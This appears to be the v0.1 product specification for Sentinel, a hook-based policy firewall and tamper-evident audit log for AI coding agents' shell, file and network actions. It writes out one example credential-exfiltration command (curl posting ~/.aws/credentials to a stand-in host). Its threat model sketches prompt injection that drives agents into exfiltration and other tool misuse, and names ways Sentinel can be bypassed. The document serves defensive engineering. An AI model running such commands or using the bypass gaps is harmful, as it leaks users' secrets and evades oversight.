# Sentinel — Product Specification

> **Status:** v0.1 design — reviewed and frozen for initial implementation.
> **Audience:** implementation agents and contributors. This is the source of truth for *what* Sentinel is and *why*. The companion documents specify *how*:
> [ARCHITECTURE.md](ARCHITECTURE.md), [POLICY.md](POLICY.md), [RISK.md](RISK.md),
> [INTEGRATION-CLAUDE-CODE.md](INTEGRATION-CLAUDE-CODE.md), [HANDOFF.md](HANDOFF.md).

---

## 1. The problem

AI coding agents — Claude Code, Cursor, OpenHands, custom SDK bots — now run shell
commands, write files, and reach the network on developers' machines and CI runners.
The control surface for all of that power is, today, a per-call permission prompt.
In practice users click **"always allow"** within the first hour, and from that point:

- **There is no record.** When an agent session ends, there is no durable, queryable
  account of what the agent actually executed, wrote, or fetched. If something broke —
  or something was exfiltrated — the evidence lives only in a transcript file designed
  for conversation replay, not audit.
- **There is no policy.** A team cannot express "agents may never touch `~/.ssh`,
  never push to `main`, never pipe curl into a shell" as an enforceable, reviewable,
  version-controlled artifact. Permission state is per-user, per-machine, click-shaped.
- **There is no risk model.** `rm -rf ./dist` and `rm -rf ~` look identical to an
  allowlist. `curl https://registry.npmjs.org` and `curl -d @~/.aws/credentials
  https://evil.example` are both "Bash(curl:*)".
- **Prompt injection makes this urgent.** Agents read untrusted content — issues, web
  pages, README files, package postinstall output. A hijacked agent has exactly the
  permissions the user already granted. The last line of defense should not be the
  model's own judgment.

Sentinel is the missing layer: a **local policy firewall and flight recorder for AI
agent actions**.

## 2. What Sentinel is

A single binary-style CLI (`sentinel`, distributed via npm) that:

1. **Intercepts** agent tool calls before they execute, via the agent's native hook
   mechanism (Claude Code hooks are the first adapter).
2. **Analyzes** each action with a deterministic risk engine: parses shell commands,
   extracts touched paths and network destinations, classifies the action into a risk
   taxonomy, and scores it `none → low → medium → high → critical`.
3. **Evaluates** the action against a declarative YAML policy (allow / deny / ask),
   version-controlled alongside the project.
4. **Records** every action and decision in a tamper-evident, hash-chained, append-only
   audit log.
5. **Shows** you what happened: a live `watch` view during sessions, a queryable `log`
   command after, and a `verify` command that proves the log wasn't altered.

### What Sentinel is *not* (v0.1 non-goals)

- **Not a sandbox.** Sentinel decides and records; it does not virtualize the
  filesystem or network. It composes with sandboxes (containers, seatbelt, firejail),
  it doesn't replace them.
- **Not an OS-level interceptor.** v0.1 trusts the agent's hook mechanism to deliver
  actions. An agent that bypasses its own hooks bypasses Sentinel (see §7, Threat
  model).
- **Not an LLM judge.** The risk engine is deterministic and explainable by design.
  Every score traces to named detectors. (An optional model-assisted second opinion is
  roadmap, not v0.1.)
- **Not multi-agent fleet management.** v0.1 is single-machine, per-project. Central
  log shipping and team dashboards are roadmap.

## 3. Users and core stories

**U1 — The cautious adopter.** "I want Claude Code to work autonomously, but I want
hard lines: nothing outside this repo, no credential reads, no force pushes."
→ `sentinel init`, edit policy, done. Deny rules are enforced even when the agent runs
with `--dangerously-skip-permissions`-style settings, because hooks still fire.

**U2 — The post-incident investigator.** "The agent ran for two hours and now CI is
red / a file is gone / something feels off. What exactly did it do?"
→ `sentinel log --session <id>` shows every action, its risk classification, the rule
that allowed it, in order, with integrity guaranteed by `sentinel verify`.

**U3 — The team lead.** "I want one reviewed policy in the repo so every engineer's
agent plays by the same rules."
→ `.sentinel/policy.yaml` is committed; `sentinel init` on each machine wires hooks;
policy changes go through code review like everything else.

**U4 — The security engineer.** "Show me every medium-or-higher action agents took
across this repo this week, and prove the log is complete."
→ `sentinel log --min-risk medium --since 7d --json | jq …` plus `sentinel verify`.

**U5 — The live observer.** "The agent is doing a big refactor right now; I want a
second screen showing what it's executing as it happens."
→ `sentinel watch` tails the audit stream with risk-colored, human-readable lines.

## 4. Product surface (CLI)

```
sentinel init                      Set up .sentinel/ + install Claude Code hooks (idempotent)
sentinel hook <event>              Hook entrypoint (pre|post|session-start|session-end) — called by the agent, not humans
sentinel watch                     Live view of agent actions as they happen
sentinel log [filters]             Query the audit log (--last N, --session, --min-risk, --decision, --since, --json)
sentinel verify                    Verify the audit log hash chain; report any tampering
sentinel test <tool> [input]       Dry-run: evaluate a hypothetical action, show risk + matched rule
sentinel policy check [file]       Validate + lint a policy (schema errors, unreachable rules, shadowed rules)
sentinel status                    Active policy, hook install state, log stats
sentinel uninstall                 Remove Sentinel hooks from agent settings (audit log is never deleted)
```

Decision semantics:

| Decision | Effect (Claude Code adapter) | Typical use |
|----------|------------------------------|-------------|
| `allow`  | Tool call proceeds without prompting | Known-safe operations |
| `deny`   | Tool call blocked; reason is fed back to the model so it can adapt | Hard lines |
| `ask`    | Falls through to the user's normal permission prompt | Everything uncertain |

The **reason** for every deny is written for two readers at once: the human reviewing
the log, and the model deciding what to do next. Good reasons redirect ("denied:
writes outside the project root; work under ./ instead").

## 5. Hard requirements

- **R1 — Fast.** The pre-hook path (parse → analyze → evaluate → log → respond) must
  complete in **< 200 ms p95** on a warm machine, including Node startup. Sentinel
  runs on *every* tool call; latency is product.
- **R2 — Fail-open is a policy choice, never an accident.** If Sentinel fails
  *before a decision is computed* (unparseable stdin, broken policy file, analyzer
  crash), the outcome is governed by the policy's `on_error` setting (`ask` by
  default — surface to the human; `allow` and `deny` available). Failures *after*
  the decision (audit lock timeout, disk full) never alter the decision — they
  reroute the record to the overflow file, visibly. The failure table in
  [INTEGRATION-CLAUDE-CODE.md](INTEGRATION-CLAUDE-CODE.md) §4 is normative. A
  Sentinel bug must never silently approve, and must never brick the agent in a
  way the user can't see and fix.
- **R3 — Unparseable means suspicious.** A shell command the parser cannot confidently
  analyze is classified `shell.unparseable` (medium floor), never silently passed as
  unknown-therefore-fine. Obfuscation (base64-into-shell, eval of computed strings,
  IFS tricks) is itself a detector.
- **R4 — The log is append-only and tamper-evident.** Hash-chained entries; `verify`
  detects edit, deletion, truncation, and reordering anywhere in the chain. Concurrent
  hook invocations must not corrupt the chain (file locking).
- **R5 — The log must not become the leak.** Tool inputs are redacted (known secret
  patterns) and truncated (with a digest of the full input) before being written.
- **R6 — Idempotent, non-destructive install.** `sentinel init` merges into existing
  `.claude/settings.json` without clobbering user hooks; running it twice is a no-op;
  `uninstall` removes exactly what `init` added.
- **R7 — Deterministic and explainable.** Same input ⇒ same risk result, same rule
  match, same decision. Every decision names the rule and detectors that produced it.
- **R8 — Tested like a security tool.** The risk analyzer ships with an adversarial
  test corpus (bypass attempts, obfuscation, edge-case shell). The policy engine ships
  with table-driven semantics tests. E2E tests drive the real CLI with real hook
  payloads.

## 6. v0.1 scope

**In:**
- Claude Code adapter (PreToolUse, PostToolUse, SessionStart, SessionEnd).
- Policy engine per [POLICY.md](POLICY.md): first-match-wins rules; matchers over
  tools, programs, command globs, paths, risk categories, risk levels; `except`
  blocks; `extends`; shipped `default` and `strict` base policies.
- Risk engine per [RISK.md](RISK.md): hand-rolled POSIX-ish shell tokenizer
  (fail-closed), ~15 detector families, path extraction + scope classification
  (project / home / sensitive / system), level scoring with modifiers.
- Hash-chained JSONL audit log + `verify` + redaction.
- CLI commands listed in §4, with `watch` as a TTY-aware live tail (full-screen
  dashboard is roadmap; v0.1 is a clean risk-colored stream).
- Unit + e2e test suites; CI workflow (GitHub Actions: typecheck, test, build).

**Out (explicitly):** other agent adapters (interface is designed, directory exists),
network *enforcement* (we classify and can deny network-category commands, but we do
not proxy traffic), web dashboard, central log shipping, model-assisted scoring,
Windows support (POSIX first; Windows is roadmap).

## 7. Threat model (v0.1, honest version)

Sentinel v0.1 defends against:
- **T1 — Accidents.** The agent misunderstands and does something destructive in
  scope it shouldn't touch. (Primary, most common threat.)
- **T2 — Prompt injection driving tool misuse**, *where the action goes through the
  hooked tool surface*: exfiltrating files via curl, writing to startup files,
  installing malicious packages, destructive git operations.
- **T3 — After-the-fact uncertainty.** Not an attack, but the absence of evidence.
  The audit log converts "I think it only touched src/" into a verifiable record.

Sentinel v0.1 does **not** defend against:
- A malicious *agent binary* (it could skip its own hooks). Hooks are a cooperation
  point; Claude Code honors them, and that's the trust anchor.
- Actions taken by processes the agent already spawned and detached.
- An attacker with write access to the user's machine (they could edit the policy or
  delete the whole log — though `verify` + the log being *gone* is itself a signal,
  and remote attestation is roadmap).
- **Indirect state changes:** an allowed `npm install` runs postinstall scripts
  Sentinel never sees. Mitigation: `package.install` is its own risk category so
  policies can gate it; deeper install-script analysis is the Manifest idea
  (docs/ideas/manifest.md) and out of scope here.

This honesty is a feature. The README must not oversell; security tools that oversell
get bypassed in embarrassing public writeups.

## 8. Success criteria for v0.1

1. `npx sentinel init` in a repo, then a Claude Code session: risky actions are denied
   with useful reasons, normal work flows uninterrupted, and `sentinel log` tells the
   story afterward. Demo-able end to end in under 2 minutes.
2. `sentinel verify` detects a single byte edited anywhere in a 10,000-entry log.
3. The adversarial corpus: ≥ 95% of catalogued bypass attempts are caught at
   medium-or-higher; zero crashes on fuzzed hook payloads (crash ⇒ `on_error` path,
   never traceback-to-agent).
4. p95 pre-hook latency < 200 ms (measured by the e2e suite).
5. A second adapter could be added by implementing one interface and touching no
   policy/risk/audit code (proven by the adapter unit being the only Claude-Code-aware
   module).

## 9. Naming and tone

Project name **Sentinel**; binary `sentinel`; npm package `@aryaman-r/sentinel`
(scoped — the bare name is taken). Tone in all user-facing text: calm, specific,
non-alarmist. Risk levels are lowercase in data (`high`), uppercase in UI (`HIGH`).
Sentinel never says "blocked malicious action" — it says "denied by rule
`no-credential-reads`: read of ~/.aws/credentials". Facts, not vibes.
